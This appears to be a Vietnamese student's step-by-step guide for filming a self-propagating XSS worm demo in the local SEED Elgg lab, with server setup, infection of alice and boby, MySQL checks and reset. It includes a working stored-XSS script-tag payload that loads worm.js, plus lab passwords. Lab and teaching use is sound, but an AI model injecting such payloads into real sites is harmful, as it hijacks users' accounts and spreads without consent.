# guide.md — Kịch bản demo SEED từ đầu (bản hoàn chỉnh)

> **Phạm vi:** lab SEED cục bộ tại `http://www.seed-server.com:8080/`.
> Không dùng Internet, không tấn công hệ thống thật.
>
> **Trạng thái đã chuẩn bị sẵn:**
> - Docker lab SEED đang chạy (`elgg-10.9.0.5`, `mysql-10.9.0.6`).
> - Hồ sơ `samy`/`alice`/`boby`/`charlie` **sạch**, chưa có payload.
> - Thư mục web server `D:\Workplace\seed-demo\serve` **đang trống**.
> - Worm server `:8000` **đang tắt**.
> - File nguồn `worm.js` nằm ở `D:\Workplace\XSS-WORM-ATMT\experiments\worm_seed\worm_payload\worm.js`.

---

## 0. Thông tin nhanh

| Mục | Giá trị |
| --- | --- |
| URL lab | `http://www.seed-server.com:8080/` |
| Attacker | `samy` / `seedsamy` (GUID 59) |
| Nạn nhân 1 | `alice` / `seedalice` (GUID 56) |
| Nạn nhân 2 | `boby` / `seedboby` (GUID 57) |
| Nạn nhân dự phòng | `charlie` / `seedcharlie` (GUID 58) |
| Thư mục web server | `D:\Workplace\seed-demo\serve` |
| File worm | `D:\Workplace\seed-demo\serve\worm.js` |
| Worm URL | `http://127.0.0.1:8000/worm.js` |
| Payload (53 ký tự) | `<script src="http://127.0.0.1:8000/worm.js"></script>` |
| Project | `D:\Workplace\XSS-WORM-ATMT` |
| Lab SEED | `D:\Workplace\seed-server-lab` |
| Lệnh nhanh | `D:\Workplace\XSS-WORM-ATMT\demo.py` |

### Lệnh nhanh (dùng `demo.py`)

| Việc | Lệnh ngắn |
| --- | --- |
| Kiểm tra lab + hồ sơ | `python demo.py status` |
| Copy `worm.js` + chạy web server | `python demo.py serve` |
| Xem DB | `python demo.py db` |
| Reset hồ sơ | `python demo.py reset` |
| (Tùy chọn) tự cài payload | `python demo.py seed` |

> Các phần dưới vẫn ghi lệnh đầy đủ để quay video; dùng `demo.py` khi chỉ muốn thao tác nhanh.
>
> Cổng 8080 thay cho 80 vì filter/AV trên máy chặn hostname + cổng 80; vẫn giữ đúng
> hostname `www.seed-server.com`.

---

## 1. Kiểm tra môi trường

### 1.1. Docker lab

```powershell
cd D:\Workplace\seed-server-lab
docker compose ps
```

**Output mong đợi:**

```text
NAME             ...   STATUS
elgg-10.9.0.5    ...   Up ...
mysql-10.9.0.6   ...   Up ...
```

Nếu chưa chạy:

```powershell
docker compose up -d
```

### 1.2. Ứng dụng trả 200

```powershell
curl.exe -s -o NUL -w "seed=%{http_code}`n" http://www.seed-server.com:8080/
```

**Output mong đợi:** `seed=200`

### 1.3. Hồ sơ sạch

```powershell
curl.exe -s http://www.seed-server.com:8080/profile/samy | Select-String 'worm.js'
```

**Output mong đợi:** không có dòng nào (payload chưa được dán).

> Kiểm tra nhanh tất cả: `python demo.py status` (chạy tại thư mục project).

---

## 2. Tạo web server và đưa `worm.js` lên

### 2.1. Tạo thư mục (nếu chưa có)

```powershell
New-Item -ItemType Directory -Force D:\Workplace\seed-demo\serve | Out-Null
Get-ChildItem D:\Workplace\seed-demo\serve
```

**Output mong đợi:** thư mục trống (không có file).

### 2.2. Đưa file `worm.js` vào thư mục

```powershell
Copy-Item D:\Workplace\XSS-WORM-ATMT\experiments\worm_seed\worm_payload\worm.js D:\Workplace\seed-demo\serve\worm.js
Get-ChildItem D:\Workplace\seed-demo\serve
```

**Output mong đợi:**

```text
    Directory: D:\Workplace\seed-demo\serve

Mode     LastWriteTime      Length Name
----     -------------      ------ ----
-a---    ...                ...    worm.js
```

Kiểm tra nhanh nội dung:

```powershell
Get-Content D:\Workplace\seed-demo\serve\worm.js | Select-String 'LAB_HOST|ATTACKER_GUID|WORM_URL'
```

**Output mong đợi:**

```text
  var LAB_HOST = "www.seed-server.com";
  var ATTACKER_GUID = 59;                         // samy
  var WORM_URL = "http://127.0.0.1:8000/worm.js";
```

> Nếu muốn quay cảnh tự tạo file: mở file nguồn trong VS Code → Ctrl+A/C → tạo file mới
> `D:\Workplace\seed-demo\serve\worm.js` → Ctrl+V → Save. Nội dung không đổi.

---

## 3. Chạy web server

Mở **Terminal A** và giữ nguyên:

```powershell
cd D:\Workplace\seed-demo\serve
python -m http.server 8000 --bind 127.0.0.1
```

**Output mong đợi:**

```text
Serving HTTP on 127.0.0.1 port 8000 (http://127.0.0.1:8000/) ...
```

Mở **Terminal B** kiểm tra:

```powershell
curl.exe -s -o NUL -w "worm=%{http_code}`n" http://127.0.0.1:8000/worm.js
```

**Output mong đợi:** `worm=200`

Mở Chrome: `http://127.0.0.1:8000/worm.js` → thấy mã JavaScript.

> Giữ Terminal A mở suốt demo. Nếu đóng, nạn nhân không tải được worm.
>
> Cách nhanh cho Phần 2.2 + 3: `python demo.py serve` (tự copy `worm.js` và chạy server).

---

## 4. Tự dán payload vào Brief Description của `samy`

1. Mở `http://www.seed-server.com:8080/`, đăng nhập `samy / seedsamy`.
2. Vào **Edit profile**:
   `http://www.seed-server.com:8080/profile/samy/edit`
3. Ô **Brief Description** phải đang **trống**.
4. F12 → **Console**, kiểm tra giới hạn:

   ```js
   document.querySelector('[name=briefdescription]').maxLength
   ```

   **Kết quả mong đợi:** `250`

5. Thử dán một chuỗi dài >250 ký tự → ô bị cắt còn 250. **Ctrl+Z** hoặc xóa trắng.
6. Dán đúng payload 53 ký tự:

   ```html
   <script src="http://127.0.0.1:8000/worm.js"></script>
   ```

   Kiểm tra độ dài:

   ```js
   '<script src="http://127.0.0.1:8000/worm.js"></script>'.length
   ```

   **Kết quả mong đợi:** `53`

7. Bấm **Save**.
8. Mở `http://www.seed-server.com:8080/profile/samy`, **Ctrl+U** → Ctrl+F `worm.js`.
   **Kết quả mong đợi:** thấy thẻ script trong HTML.
9. **About me** của `samy` vẫn trống (đúng: samy không tự hack mình).

---

## 5. Tấn công nạn nhân 1 — `alice`

1. Đăng xuất `samy`; đăng nhập `alice / seedalice`.
2. F12 → **Network**, tick **Disable cache**.
3. Mở `http://www.seed-server.com:8080/profile/samy`.
4. Trong Network, tìm `worm.js` → **Status 200**.
5. Console gõ:

   ```js
   window.__wormLab
   ```

   Sau 2–3 giây, **kết quả mong đợi:** `{status: "done:200"}`.

6. Chờ 2–3 giây, bấm **F5**.
7. Kiểm tra hồ sơ `alice`:
   - **About me** = `Tài khoản này đã bị Hack bởi 23001913`
   - **Friends** (`/friends/alice`) có **Samy**.
   - **Ctrl+U** → Ctrl+F `worm.js` → thấy `<script src="http://127.0.0.1:8000/worm.js"></script>`.

**Kết quả mong đợi:** alice bị đổi cả 3 thứ.

---

## 6. Tự lan sang nạn nhân 2 — `boby`

1. Đăng xuất `alice`; đăng nhập `boby / seedboby`.
2. **Không** mở hồ sơ `samy`; mở `http://www.seed-server.com:8080/profile/alice`.
3. Network: `worm.js` **200**.
4. Chờ 2–3 giây, **F5**.
5. Kiểm tra `boby`: About me bị đổi, Friends có **Samy**, Brief Description chứa payload.

**Kết quả mong đợi:** boby bị lây từ hồ sơ alice → chuỗi tự lan.

---

## 7. Xác minh bằng MySQL

```powershell
cd D:\Workplace\XSS-WORM-ATMT
python demo.py db
```

**Output mong đợi (rút gọn):**

```text
56  profile:briefdescription  <script src="http://127.0.0.1:8000/worm.js"></script>  2
56  profile:description       Tài khoản này đã bị Hack bởi 23001913                2
57  profile:briefdescription  <script src="http://127.0.0.1:8000/worm.js"></script>  2
57  profile:description       Tài khoản này đã bị Hack bởi 23001913                2
59  profile:briefdescription  <script src="http://127.0.0.1:8000/worm.js"></script>  2
56  59
57  59
```

> `2>$null` để ẩn warning “Using a password on the command line” của MySQL client.

**Lệnh đầy đủ (nếu không dùng `demo.py`):**

```powershell
docker exec mysql-10.9.0.6 mysql -useed -pdees elgg_seed -e "SELECT entity_guid,name,LEFT(value,60) AS v,access_id FROM elgg_annotations WHERE name LIKE 'profile:%' ORDER BY entity_guid,name; SELECT guid_one,guid_two FROM elgg_entity_relationships WHERE relationship='friend';" 2>$null
```

---

## 8. Khôi phục sau demo

```powershell
cd D:\Workplace\XSS-WORM-ATMT
python demo.py reset
```

**Output mong đợi:**

```text
[+] samy     đã khôi phục
[+] alice    đã khôi phục
[+] boby     đã khôi phục
[+] charlie  đã khôi phục
[+] Đã khôi phục. Chạy seed.py để cài lại payload cho samy.
```

Kiểm tra lại:

```powershell
curl.exe -s http://www.seed-server.com:8080/profile/samy | Select-String 'worm.js'
```

**Output mong đợi:** không có dòng nào.

> Không xóa Docker/volume. `reset.py` chỉ xóa payload/About me và quan hệ bạn bè.
> Bỏ qua dòng “Chạy seed.py…” — kịch bản này dán payload thủ công ở Phần 4.
> Lệnh đầy đủ nếu không dùng `demo.py`: `python experiments\worm_seed\tools\reset.py`.

---

## 9. Checklist quay video (4 yêu cầu của thầy)

| Yêu cầu | Quay ở phần |
| --- | --- |
| 1. Khai thác Brief Description bị giới hạn 250 ký tự | Phần 4 |
| 2. Tạo web server chứa file `.js` | Phần 2 + 3 |
| 3. Nội dung file `worm.js` | Phần 2 (mở file, chỉ 3 khối a/b/c) |
| 4. Quá trình tấn công + tự lan | Phần 5 + 6 (xác minh Phần 7) |

Lưu ý khi quay:

- Dùng `http://www.seed-server.com:8080/`; nói rõ lab publish 8080 để tránh filter cổng 80.
- **Ctrl+F5** trước mỗi cảnh; bật **Disable cache** trong Network.
- Không quay `.env`, mật khẩu, token, cookie.
- Kết thúc bằng Phần 7 (MySQL) và Phần 8 (reset) để chứng minh khôi phục.

---

## 10. Lỗi thường gặp

| Hiện tượng | Nguyên nhân / cách xử lý |
| --- | --- |
| `worm=000` | Web server chưa chạy hoặc đã đóng Terminal A. Chạy lại Phần 3. |
| `worm.js` 200 nhưng không có hiệu ứng | Chờ 2–3 s; xem Console `window.__wormLab.status`; đảm bảo server 8000 còn sống. |
| Không thấy `worm.js` trong Network | Chưa dán payload vào samy (Phần 4); server tắt; đang mở sai hồ sơ nguồn. |
| About me có nhãn nhưng trống | Hai POST đua nhau do payload xuất hiện 2 lần; chạy `reset.py` rồi làm lại. |
| Trang hiện dữ liệu cũ | Ctrl+F5; xóa cache Elgg: `docker exec elgg-10.9.0.5 sh -c "rm -rf /var/elgg-data/caches/stash"` rồi `docker restart elgg-10.9.0.5`. |
| Đăng nhập sai | Dùng đúng mật khẩu lab: `seedsamy`, `seedalice`, `seedboby`, `seedcharlie`. |
| Port 8000 bận | `netstat -ano | findstr :8000`, tắt process đang giữ; hoặc dùng cổng khác và đổi `WORM_URL` + payload. |
| Chrome báo `ERR_BLOCKED_BY_CLIENT` | Đang mở cổng 80; dùng đúng `:8080`. |
| DB query báo warning password | Warning của MySQL client, không ảnh hưởng; dùng `2>$null`. |

---

## 11. Đường dẫn file quan trọng

| File | Vai trò |
| --- | --- |
| `D:\Workplace\seed-demo\serve\worm.js` | File worm đang được phục vụ |
| `D:\Workplace\XSS-WORM-ATMT\demo.py` | Lệnh nhanh `status` / `serve` / `db` / `reset` |
| `D:\Workplace\XSS-WORM-ATMT\experiments\worm_seed\worm_payload\worm.js` | File nguồn để copy |
| `D:\Workplace\XSS-WORM-ATMT\experiments\worm_seed\tools\reset.py` | Khôi phục hồ sơ |
| `D:\Workplace\XSS-WORM-ATMT\experiments\worm_seed\README.md` | Hướng dẫn module SEED |
| `D:\Workplace\seed-server-lab\docker-compose.yml` | Lab SEED (publish 8080) |

---

## 12. Bắt đầu

Làm **Phần 1 → 4** trước. Khi tới Phần 4, bạn sẽ thấy đúng cảnh “từ con số 0”:
Brief Description trống → dán payload thủ công → Save → sang `alice` kích hoạt worm.
